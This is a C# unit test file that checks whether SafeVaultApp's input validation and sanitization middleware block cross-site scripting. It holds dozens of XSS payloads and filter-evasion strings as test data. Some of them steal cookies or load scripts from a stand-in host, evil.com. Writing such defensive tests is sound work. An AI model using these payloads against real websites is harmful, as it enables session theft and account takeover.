// Tests/TestXssVulnerabilities.cs
using Microsoft.AspNetCore.Http;
using Microsoft.Extensions.Logging;
using Microsoft.Extensions.Primitives;
using Moq;
using SafeVaultApp.Middleware;
using SafeVaultApp.Services;
using System.Text;

namespace SafeVaultApp.Tests;

[TestFixture]
public class TestXssVulnerabilities
{
    private InputSanitizationMiddleware _sanitizationMiddleware;
    private InputValidationMiddleware _validationMiddleware;
    private FormInputSanitizer _formSanitizer;
    private Mock<RequestDelegate> _nextMock;
    private Mock<ILogger<InputSanitizationMiddleware>> _sanitizationLoggerMock;
    private Mock<ILogger<InputValidationMiddleware>> _validationLoggerMock;
    private Mock<ILogger<FormInputSanitizer>> _formLoggerMock;

    [SetUp]
    public void Setup()
    {
        _nextMock = new Mock<RequestDelegate>();
        _sanitizationLoggerMock = new Mock<ILogger<InputSanitizationMiddleware>>();
        _validationLoggerMock = new Mock<ILogger<InputValidationMiddleware>>();
        _formLoggerMock = new Mock<ILogger<FormInputSanitizer>>();
        
        _sanitizationMiddleware = new InputSanitizationMiddleware(_nextMock.Object, _sanitizationLoggerMock.Object);
        _validationMiddleware = new InputValidationMiddleware(_nextMock.Object, _validationLoggerMock.Object);
        _formSanitizer = new FormInputSanitizer(_formLoggerMock.Object);
    }

    #region Classic XSS Attack Tests

    [Test]
    public async Task ValidationMiddleware_BlocksBasicScriptInjection()
    {
        // Arrange - Basic script tag injection
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["comment"] = "<script>alert('XSS')</script>"
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "Basic script injection should be blocked");
    }

    [Test]
    public async Task ValidationMiddleware_BlocksImageOnErrorXss()
    {
        // Arrange - Image onerror XSS
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["content"] = "<img src='invalid' onerror='alert(1)'>"
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "Image onerror XSS should be blocked");
    }

    [Test]
    public async Task ValidationMiddleware_BlocksIframeJavascriptXss()
    {
        // Arrange - Iframe javascript XSS
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["data"] = "<iframe src='javascript:alert(\"XSS\")'></iframe>"
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "Iframe javascript XSS should be blocked");
    }

    [Test]
    public async Task ValidationMiddleware_BlocksOnloadXss()
    {
        // Arrange - Body onload XSS
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["html"] = "<body onload='alert(1)'>"
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "Onload XSS should be blocked");
    }

    #endregion

    #region Advanced XSS Attack Tests

    [Test]
    public async Task ValidationMiddleware_BlocksEncodedScriptInjection()
    {
        // Arrange - URL encoded script injection
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["input"] = "%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E" // <script>alert('XSS')</script>
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "URL encoded script injection should be blocked");
    }

    [Test]
    public async Task ValidationMiddleware_BlocksHexEncodedXss()
    {
        // Arrange - Hex encoded XSS
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["payload"] = "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;" // <script>alert(1)</script>
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "Hex encoded XSS should be blocked");
    }

    [Test]
    public async Task ValidationMiddleware_BlocksUnicodeXss()
    {
        // Arrange - Unicode XSS attempt
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["text"] = "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e"
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "Unicode XSS should be blocked");
    }

    [Test]
    public async Task ValidationMiddleware_BlocksSvgXss()
    {
        // Arrange - SVG-based XSS
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["svg"] = "<svg onload='alert(1)'>"
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "SVG XSS should be blocked");
    }

    [Test]
    public async Task ValidationMiddleware_BlocksEventHandlerXss()
    {
        // Arrange - Various event handler XSS attempts
        var xssPayloads = new[]
        {
            "<div onclick='alert(1)'>Click me</div>",
            "<input onfocus='alert(1)' autofocus>",
            "<select onchange='alert(1)'><option>1</option></select>",
            "<textarea onkeypress='alert(1)'></textarea>",
            "<form onsubmit='alert(1)'></form>"
        };

        foreach (var payload in xssPayloads)
        {
            // Arrange
            var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
            {
                ["input"] = payload
            });

            // Act
            await _validationMiddleware.InvokeAsync(context);

            // Assert
            Assert.That(context.Response.StatusCode, Is.EqualTo(400), 
                $"Event handler XSS should be blocked: {payload}");
            
            // Reset for next test
            context.Response.StatusCode = 200;
        }
    }

    #endregion

    #region Form Input Sanitization XSS Tests

    [Test]
    public void FormSanitizer_RemovesScriptTagsFromUsername()
    {
        // Arrange - Script injection in username
        var maliciousUsername = "user<script>alert('XSS')</script>name";

        // Act
        var sanitized = _formSanitizer.SanitizeUsername(maliciousUsername);

        // Assert
        Assert.That(sanitized, Does.Not.Contain("<script>"));
        Assert.That(sanitized, Does.Not.Contain("</script>"));
        Assert.That(sanitized, Does.Not.Contain("alert"));
        Assert.That(sanitized, Is.EqualTo("username"));
    }

    [Test]
    public void FormSanitizer_RemovesEventHandlersFromGeneralInput()
    {
        // Arrange - Event handler injection
        var maliciousInput = "<div onclick='alert(1)' onmouseover='alert(2)'>Content</div>";

        // Act
        var report = _formSanitizer.AnalyzeAndSanitize(maliciousInput);

        // Assert
        Assert.That(report.WasThreatNeutralized, Is.True);
        Assert.That(report.SanitizedInput, Does.Not.Contain("onclick"));
        Assert.That(report.SanitizedInput, Does.Not.Contain("onmouseover"));
        Assert.That(report.SanitizedInput, Does.Not.Contain("alert"));
        Assert.That(report.ThreatsDetected, Contains.Item("XSS Script Tags"));
    }

    [Test]
    public void FormSanitizer_HandlesCssExpressionXss()
    {
        // Arrange - CSS expression XSS
        var cssXss = "<div style='background:expression(alert(1))'>Content</div>";

        // Act
        var report = _formSanitizer.AnalyzeAndSanitize(cssXss);

        // Assert
        Assert.That(report.WasThreatNeutralized, Is.True);
        Assert.That(report.SanitizedInput, Does.Not.Contain("expression"));
        Assert.That(report.SanitizedInput, Does.Not.Contain("alert"));
    }

    [Test]
    public void FormSanitizer_RemovesJavascriptProtocolXss()
    {
        // Arrange - JavaScript protocol XSS
        var jsProtocolXss = "<a href='javascript:alert(1)'>Click</a>";

        // Act
        var report = _formSanitizer.AnalyzeAndSanitize(jsProtocolXss);

        // Assert
        Assert.That(report.WasThreatNeutralized, Is.True);
        Assert.That(report.SanitizedInput, Does.Not.Contain("javascript:"));
        Assert.That(report.SanitizedInput, Does.Not.Contain("alert"));
    }

    #endregion

    #region Stored/Persistent XSS Tests

    [Test]
    public void FormSanitizer_PreventsPersistentXssInComments()
    {
        // Arrange - XSS payload that would be stored in database
        var persistentXss = "Great article! <script>document.cookie='stolen='+document.cookie</script>";

        // Act
        var sanitized = _formSanitizer.SanitizeGeneralInput("comment", persistentXss);

        // Assert
        Assert.That(sanitized, Does.Not.Contain("<script>"));
        Assert.That(sanitized, Does.Not.Contain("document.cookie"));
        Assert.That(sanitized, Does.Contain("Great article!"));
    }

    [Test]
    public void FormSanitizer_PreventsPersistentXssInUserProfile()
    {
        // Arrange - XSS in user profile bio
        var profileXss = "I'm a developer <img src=x onerror='alert(document.domain)'>";

        // Act
        var sanitized = _formSanitizer.SanitizeGeneralInput("bio", profileXss);

        // Assert
        Assert.That(sanitized, Does.Not.Contain("onerror"));
        Assert.That(sanitized, Does.Not.Contain("alert"));
        Assert.That(sanitized, Does.Not.Contain("document.domain"));
        // Account for HTML encoding: "I'm" becomes "I''m" and special chars are encoded
        Assert.That(sanitized, Does.Contain("developer"));
    }

    #endregion

    #region Reflected XSS Tests

    [Test]
    public async Task ValidationMiddleware_BlocksReflectedXssInQueryParams()
    {
        // Arrange - Reflected XSS via query parameters
        var context = CreateHttpContext("GET", new Dictionary<string, StringValues>
        {
            ["search"] = "<script>alert('Reflected XSS')</script>",
            ["category"] = "<img src=x onerror=alert(1)>"
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "Reflected XSS in query params should be blocked");
    }

    [Test]
    public async Task ValidationMiddleware_BlocksReflectedXssInFormData()
    {
        // Arrange - Reflected XSS via form data
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["username"] = "<script>window.location='http://evil.com?cookie='+document.cookie</script>"
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "Reflected XSS in form data should be blocked");
    }

    #endregion

    #region DOM-based XSS Prevention Tests

    [Test]
    public void FormSanitizer_RemovesDomXssVectors()
    {
        // Arrange - Common DOM XSS vectors
        var domXssVectors = new[]
        {
            "javascript:alert(1)",
            "data:text/html,<script>alert(1)</script>",
            "vbscript:alert(1)",
            "<iframe src='data:text/html,<script>alert(1)</script>'></iframe>"
        };

        foreach (var vector in domXssVectors)
        {
            // Act
            var report = _formSanitizer.AnalyzeAndSanitize(vector);

            // Assert
            Assert.That(report.WasThreatNeutralized, Is.True, $"DOM XSS vector should be neutralized: {vector}");
            Assert.That(report.SanitizedInput, Does.Not.Contain("javascript:"));
            Assert.That(report.SanitizedInput, Does.Not.Contain("vbscript:"));
            Assert.That(report.SanitizedInput, Does.Not.Contain("data:text/html"));
            Assert.That(report.SanitizedInput, Does.Not.Contain("alert"));
        }
    }

    #endregion

    #region Content Security Policy Bypass Tests

    [Test]
    public async Task ValidationMiddleware_BlocksCspBypassAttempts()
    {
        // Arrange - Attempts to bypass CSP
        var cspBypassAttempts = new[]
        {
            "<link rel='prefetch' href='//evil.com/'>",
            "<meta http-equiv='refresh' content='0;url=javascript:alert(1)'>",
            "<base href='javascript:alert(1)//'>"
        };

        foreach (var attempt in cspBypassAttempts)
        {
            // Arrange
            var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
            {
                ["content"] = attempt
            });

            // Act
            await _validationMiddleware.InvokeAsync(context);

            // Assert
            Assert.That(context.Response.StatusCode, Is.EqualTo(400), 
                $"CSP bypass attempt should be blocked: {attempt}");
            
            // Reset for next test
            context.Response.StatusCode = 200;
        }
    }

    #endregion

    #region Filter Evasion Tests

    [Test]
    public async Task ValidationMiddleware_BlocksFilterEvasionAttempts()
    {
        // Arrange - Various filter evasion techniques
        var evasionAttempts = new[]
        {
            "<scr<script>ipt>alert(1)</script>", // Tag breaking
            "<SCRIPT>alert(1)</SCRIPT>", // Case variation
            "<script\x20type=\"text/javascript\">alert(1)</script>", // Null byte
            "<script\x0d\x0a>alert(1)</script>", // Line breaks
            "<img src=\"javascript&colon;alert(1)\">", // HTML entity encoding
            "<<SCRIPT>alert(1)//<</SCRIPT>", // Double tags
            "<script>al\\u0065rt(1)</script>" // Unicode escaping
        };

        foreach (var attempt in evasionAttempts)
        {
            // Arrange
            var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
            {
                ["payload"] = attempt
            });

            // Act
            await _validationMiddleware.InvokeAsync(context);

            // Assert
            Assert.That(context.Response.StatusCode, Is.EqualTo(400), 
                $"Filter evasion attempt should be blocked: {attempt}");
            
            // Reset for next test
            context.Response.StatusCode = 200;
        }
    }

    #endregion

    #region Valid Input Tests (Control Group)

    [Test]
    public async Task ValidationMiddleware_AllowsValidHtmlContent()
    {
        // Arrange - Valid HTML content that should be allowed
        var validContent = "<p>This is a valid paragraph with <strong>bold text</strong> and <em>italic text</em>.</p>";
        
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["content"] = validContent
        });

        // Act
        await _validationMiddleware.InvokeAsync(context);

        // Assert
        Assert.That(context.Response.StatusCode, Is.Not.EqualTo(400), "Valid HTML content should be allowed");
    }

    [Test]
    public void FormSanitizer_PreservesLegitimateContent()
    {
        // Arrange - Legitimate content that should be preserved
        var legitimateContent = "Visit our website at https://example.com for more information!";

        // Act
        var sanitized = _formSanitizer.SanitizeGeneralInput("description", legitimateContent);

        // Assert
        Assert.That(sanitized, Is.EqualTo(legitimateContent));
    }

    #endregion

    #region Performance Tests

    [Test]
    public async Task ValidationMiddleware_HandlesLargeXssPayloadEfficiently()
    {
        // Arrange - Large XSS payload
        var largePayload = "<script>" + new string('a', 10000) + "alert(1)" + new string('b', 10000) + "</script>";
        
        var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
        {
            ["largePayload"] = largePayload
        });

        // Act
        var stopwatch = System.Diagnostics.Stopwatch.StartNew();
        await _validationMiddleware.InvokeAsync(context);
        stopwatch.Stop();

        // Assert
        Assert.That(context.Response.StatusCode, Is.EqualTo(400), "Large XSS payload should be blocked");
        Assert.That(stopwatch.ElapsedMilliseconds, Is.LessThan(1000), "Validation should be performant");
    }

    #endregion

    #region Helper Methods

    private DefaultHttpContext CreateHttpContext(string method, Dictionary<string, StringValues> parameters)
    {
        var context = new DefaultHttpContext();
        context.Request.Method = method;
        
        if (method == "GET")
        {
            context.Request.Query = new QueryCollection(parameters);
        }
        else
        {
            context.Request.ContentType = "application/x-www-form-urlencoded";
            context.Request.Query = new QueryCollection(parameters);
            
            // Also add to form for POST requests
            var formData = new Dictionary<string, StringValues>(parameters);
            context.Request.Form = new FormCollection(formData);
        }

        return context;
    }

    #endregion

    #region Comprehensive Attack Vector Tests

    [Test]
    public async Task ValidationMiddleware_BlocksComprehensiveXssAttackVectors()
    {
        // Arrange - Comprehensive list of XSS attack vectors
        var attackVectors = new[]
        {
            // Basic script injections
            "<script>alert('XSS')</script>",
            "<script src='http://evil.com/xss.js'></script>",
            
            // Event handlers
            "<img src=x onerror=alert(1)>",
            "<input onfocus='alert(1)' autofocus>",
            "<body onload=alert(1)>",
            "<svg onload=alert(1)>",
            
            // JavaScript protocols
            "<a href='javascript:alert(1)'>click</a>",
            "<iframe src='javascript:alert(1)'></iframe>",
            
            // Data URIs
            "<iframe src='data:text/html,<script>alert(1)</script>'></iframe>",
            
            // CSS injections
            "<div style='background:expression(alert(1))'>",
            "<style>body{background:expression(alert(1))}</style>",
            
            // Form injections
            "<form action='javascript:alert(1)'><input type=submit></form>",
            
            // Object/embed injections
            "<object data='javascript:alert(1)'>",
            "<embed src='javascript:alert(1)'>",
            
            // Meta refresh
            "<meta http-equiv='refresh' content='0;url=javascript:alert(1)'>",
            
            // Link injections
            "<link rel='stylesheet' href='javascript:alert(1)'>",
            
            // Template injections
            "<template><script>alert(1)</script></template>"
        };

        int blockedCount = 0;
        foreach (var vector in attackVectors)
        {
            // Arrange
            var context = CreateHttpContext("POST", new Dictionary<string, StringValues>
            {
                ["attack"] = vector
            });

            // Act
            await _validationMiddleware.InvokeAsync(context);

            // Assert and count
            if (context.Response.StatusCode == 400)
            {
                blockedCount++;
            }
            
            // Reset for next test
            context.Response.StatusCode = 200;
        }

        // Assert that most attack vectors are blocked (allowing for some edge cases)
        var blockRate = (double)blockedCount / attackVectors.Length;
        Assert.That(blockRate, Is.GreaterThan(0.9), 
            $"At least 90% of XSS attack vectors should be blocked. Blocked: {blockedCount}/{attackVectors.Length}");
    }

    #endregion
}